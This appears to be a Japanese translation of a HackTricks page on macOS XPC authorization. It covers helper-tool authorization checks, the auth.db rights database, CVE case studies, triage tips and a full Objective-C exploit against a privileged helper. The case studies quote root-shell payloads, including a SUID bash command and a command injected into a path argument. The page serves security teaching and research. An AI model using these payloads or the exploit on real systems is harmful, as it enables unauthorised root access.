# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>macOS XPC認証

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>XPC認証

Appleは、接続しているプロセスに**公開されたXPCメソッドを呼び出す権限があるか**を認証する別の方法も提供しています。<sup>[[2]](#references)</sup>

アプリケーションが**特権ユーザーとして操作を実行する**必要がある場合、通常はアプリを特権ユーザーとして実行する代わりに、root権限でHelperToolをXPCサービスとしてインストールし、アプリから呼び出して操作を実行できるようにします。ただし、サービスを呼び出すアプリには十分な認証が必要です。

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnectionは常にYES

例として、[EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample)があります。`App/AppDelegate.m`では、**接続**先の**HelperTool**を指定しています。`HelperTool/HelperTool.m`の関数 **`shouldAcceptNewConnection`** は、先ほど示した要件を**一切確認しません**。常にYESを返します。<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

この確認を適切に設定する方法について詳しくは、次を参照してください。


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>アプリケーションの権限

ただし、HelperToolのメソッドが呼び出される際には、**認証が行われています**。

アプリの起動後、`App/AppDelegate.m`の関数 **`applicationDidFinishLaunching`** は空の認証参照を作成します。これは常に成功するはずです。\
続いて、`setupAuthorizationRights`を呼び出し、その認証参照に**いくつかの権限を追加**しようとします。

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

`Common/Common.m`の関数`setupAuthorizationRights`は、アプリケーションの権限を認証データベース`/var/db/auth.db`に保存します。まだデータベースにない権限だけを追加する点に注目してください。

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

アプリケーションの権限を取得するために使われるのは`enumerateRightsUsingBlock`関数です。権限は`commandInfo`で定義されています。

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

つまり、この処理の最後には、`commandInfo`内で宣言された権限が`/var/db/auth.db`に保存されます。**認証を**必要とする**各メソッド**について、データベースには**権限名**と **`kCommandKeyAuthRightDefault`** が含まれます。後者は、**誰がこの権限を取得できるかを示します**。<sup>[[1]](#references)</sup>

誰が権限にアクセスできるかを示すスコープはいくつかあります。その一部は[AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)で定義されています（[一覧はこちら](https://www.dssw.co.uk/reference/authorization-rights/)）。要約すると、次のとおりです。<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">名前</th><th width="165">値</th><th>説明</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>誰でも</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>誰もいない</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>現在のユーザーは管理者（admin グループのメンバー）である必要があります</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>ユーザーに認証を求めます。</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>ユーザーに認証を求めます。ユーザーは管理者（admin グループのメンバー）である必要があります</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>ルールを指定する</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>右側に補足コメントを入力する</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>権限の検証

`HelperTool/HelperTool.m` の関数 **`readLicenseKeyAuthorization`** は、**`checkAuthorization`** 関数を呼び出して、呼び出し元が**このメソッドを実行する権限を持つか**確認します。この関数は、呼び出し元プロセスから送信された **authData** が**正しい形式**であることを確認し、続いて特定のメソッドを呼び出す**権限を得るために必要な条件**を確認します。すべて正常に処理されると、**返される `error` は `nil`** になります。

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

そのメソッドを呼び出す**権限を得るための要件を確認する**ために、`authorizationRightForCommand` は前述の **`commandInfo`** オブジェクトを確認します。次に **`AuthorizationCopyRights`** を呼び出し、呼び出し元がその関数を呼び出す**権限を持っているかどうか**を確認します（フラグによってユーザーとの対話が可能になることに注意してください）。<sup>[[1]](#references)[[3]](#references)</sup>

この場合、関数 `readLicenseKeyAuthorization` を呼び出すための `kCommandKeyAuthRightDefault` は `@kAuthorizationRuleClassAllow` に設定されています。したがって、**誰でも呼び出すことができます**。

### <span class="translation-source-anchor" id="db-information"></span>データベース情報

この情報は `/var/db/auth.db` に保存されていると説明しました。次のコマンドですべての保存済みルールを一覧表示できます。

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

次に、誰がその権限にアクセスできるかを次のコマンドで確認できます。

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>制限の緩い権限

[**こちら**](https://www.dssw.co.uk/reference/authorization-rights/)で**すべての権限設定**を確認できますが、ユーザーとの対話を必要としない組み合わせは次のとおりです。<sup>[[10]](#references)</sup>

1. **'ユーザーを認証する': 'false'**
   - これは最も直接的なキーです。`false` に設定すると、この権限を得るためにユーザー認証が不要であることを示します。
   - これは、**以下の2つのいずれか、またはユーザーが所属する必要のあるグループの指定と組み合わせて**使用します。
2. **'ルートを許可': 'true'**
   - ユーザーが root ユーザーとして操作していて（root ユーザーには昇格された権限があります）、このキーが `true` に設定されている場合、root ユーザーは追加の認証なしでこの権限を得られる可能性があります。ただし通常、rootユーザーになるにはすでに認証が必要です。そのため、ほとんどのユーザーにとってこれは「認証なし」の状況ではありません。
3. **'セッション所有者': 'true'**
   - `true`に設定すると、セッションの所有者（現在ログインしているユーザー）には自動的にこの権限が与えられます。ユーザーがすでにログインしている場合、追加の認証を回避できることがあります。
4. **'shared': 'true'**
   - このキーは認証なしで権限を付与するものではありません。代わりに、`true`に設定すると、いったん権限が認証された後は、各プロセスが再認証しなくても複数のプロセス間で共有できます。ただし、`'authenticate-user': 'false'`などの他のキーと組み合わせない限り、権限を最初に付与する際には引き続き認証が必要です。

興味深い権限を取得するには、[**このスクリプトを使用**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9)できます。

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>認可バイパスの事例

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**：特権Machサービス`com.acustica.HelperTool`はすべての接続を受け入れ、その`checkAuthorization:`ルーチンは`AuthorizationCopyRights(NULL, …)`を呼び出すため、32バイトのデータなら何でも通過します。続いて`executeCommand:authorization:withReply:`は、攻撃者が制御するカンマ区切り文字列をroot権限で`NSTask`に渡すため、たとえば次のようなペイロードで：

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

簡単にSUID rootシェルを作成できます。詳細は[こちらの記事](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)をご覧ください。<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – Plugin Alliance InstallationHelper**：リスナーは常にYESを返し、`checkAuthorization:`には同じNULLを使った`AuthorizationCopyRights`のパターンが見られます。メソッド`exchangeAppWithReply:`は攻撃者の入力を`system()`文字列に2回連結するため、`appPath`にシェルのメタ文字を注入すると（例：`"/Applications/Test.app";chmod 4755 /tmp/rootbash;`）、Machサービス`com.plugin-alliance.pa-installationhelper`経由でroot権限のコード実行が可能になります。詳細は[こちら](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)をご覧ください。<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Jamf Compliance Editor helper**：監査を実行すると`/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`が配置され、Machサービス`com.jamf.complianceeditor.helper`が公開され、呼び出し元の`AuthorizationExternalForm`やコード署名を検証せずに`-executeScriptAt:arguments:then:`が公開されます。簡単なエクスプロイトでは、空の参照を`AuthorizationCreate`で作成し、`[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]`を使って接続してから、このメソッドを呼び出して任意のバイナリをroot権限で実行します。完全なリバースエンジニアリングの記録（PoC付き）は[Mykola Grymalyukの記事](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)をご覧ください。<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – FortiClient Mac helper**：FortiClient Mac 7.0.0～7.0.14、7.2.0～7.2.8、および7.4.0～7.4.2は、認可チェックのない特権ヘルパーに到達する細工されたXPCメッセージを受け入れていました。ヘルパーは自身の特権付き`AuthorizationRef`を信頼していたため、サービスにメッセージを送信できるローカルユーザーなら誰でも、root権限で任意の設定変更やコマンド実行を強制できました。詳細は[SentinelOneの勧告概要](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)をご覧ください。<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>迅速なトリアージのヒント

- アプリにGUIとヘルパーの両方が含まれている場合は、それぞれのコード要件を比較し、`shouldAcceptNewConnection`が`-setCodeSigningRequirement:`（または`SecCodeCopySigningInformation`による検証）でリスナーを制限しているか確認してください。チェックが欠けていると、Jamfの事例のようなCWE-863の問題につながることがよくあります。簡単に確認するには、次のようにします。

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- ヘルパーが許可していると*考えている*内容と、クライアントが渡す内容を比較します。リバースエンジニアリングでは、`AuthorizationCopyRights`にブレークポイントを設定し、`AuthorizationRef`がヘルパー自身の特権コンテキストではなく、`AuthorizationCreateFromExternalForm`（クライアントが提供）に由来することを確認してください。そうでなければ、上記の事例と同様のCWE-863パターンを見つけた可能性が高いです。

## <span class="translation-source-anchor" id="reversing-authorization"></span>認可処理のリバースエンジニアリング

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>EvenBetterAuthorizationが使われているか確認する

次の関数が見つかった場合：**`[HelperTool checkAuthorization:command:]`**、おそらくそのプロセスは、前述の認可スキーマを使用しています。

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

この関数が、`AuthorizationCreateFromExternalForm`、`authorizationRightForCommand`、`AuthorizationCopyRights`、`AuthorizationFree`などのAPIを呼び出す場合、[**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154)パターンを使用しています。

**`/var/db/auth.db`** を確認し、ユーザーの操作なしに、特権を要するアクションを呼び出す権限を取得できるかどうかを調べます。

### <span class="translation-source-anchor" id="protocol-communication"></span>プロトコル通信

次に、XPCサービスとの通信を確立できるよう、プロトコルのスキーマを見つける必要があります。

**`shouldAcceptNewConnection`** 関数から、エクスポートされているプロトコルがわかります。

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

この場合、EvenBetterAuthorizationSampleと同じです。[**この行を確認してください**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94)。

使用されているプロトコル名がわかれば、次の方法で**ヘッダー定義をダンプできます**。

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

最後に、通信を確立するため、公開されている**Machサービスの名前**を確認する必要があります。これを見つける方法はいくつかあります。

- **`[HelperTool init]`** では、使用されているMachサービスを確認できます。

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- launchdのplist内：

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>エクスプロイトの例

この例では、次のものを作成します。

- 関数を含むプロトコルの定義
- アクセスを要求するために使う、空の認証情報
- XPCサービスへの接続
- 接続に成功した場合の関数呼び出し

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>悪用されたその他のXPC特権ヘルパー

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Apple Developer — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html)（[GitHub上のミラー](https://github.com/brenwell/EvenBetterAuthorizationSample)）
- [2] [Apple Developer — 認可サービス](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple Developer — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395：Jamf Compliance Editorの権限昇格](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251：FortiClient Macの権限昇格の脆弱性](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – macOSのAquarius DesktopにおけるAcustica Audio HelperTool XPCサービスのローカル権限昇格](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – Plugin Alliance InstallationHelper XPCサービスのローカル権限昇格](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805：Apple EndpointSecurityフレームワークの権限昇格（SecureLayer7）](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Appleオープンソース — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [認可権限リファレンス（dssw.co.uk）](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
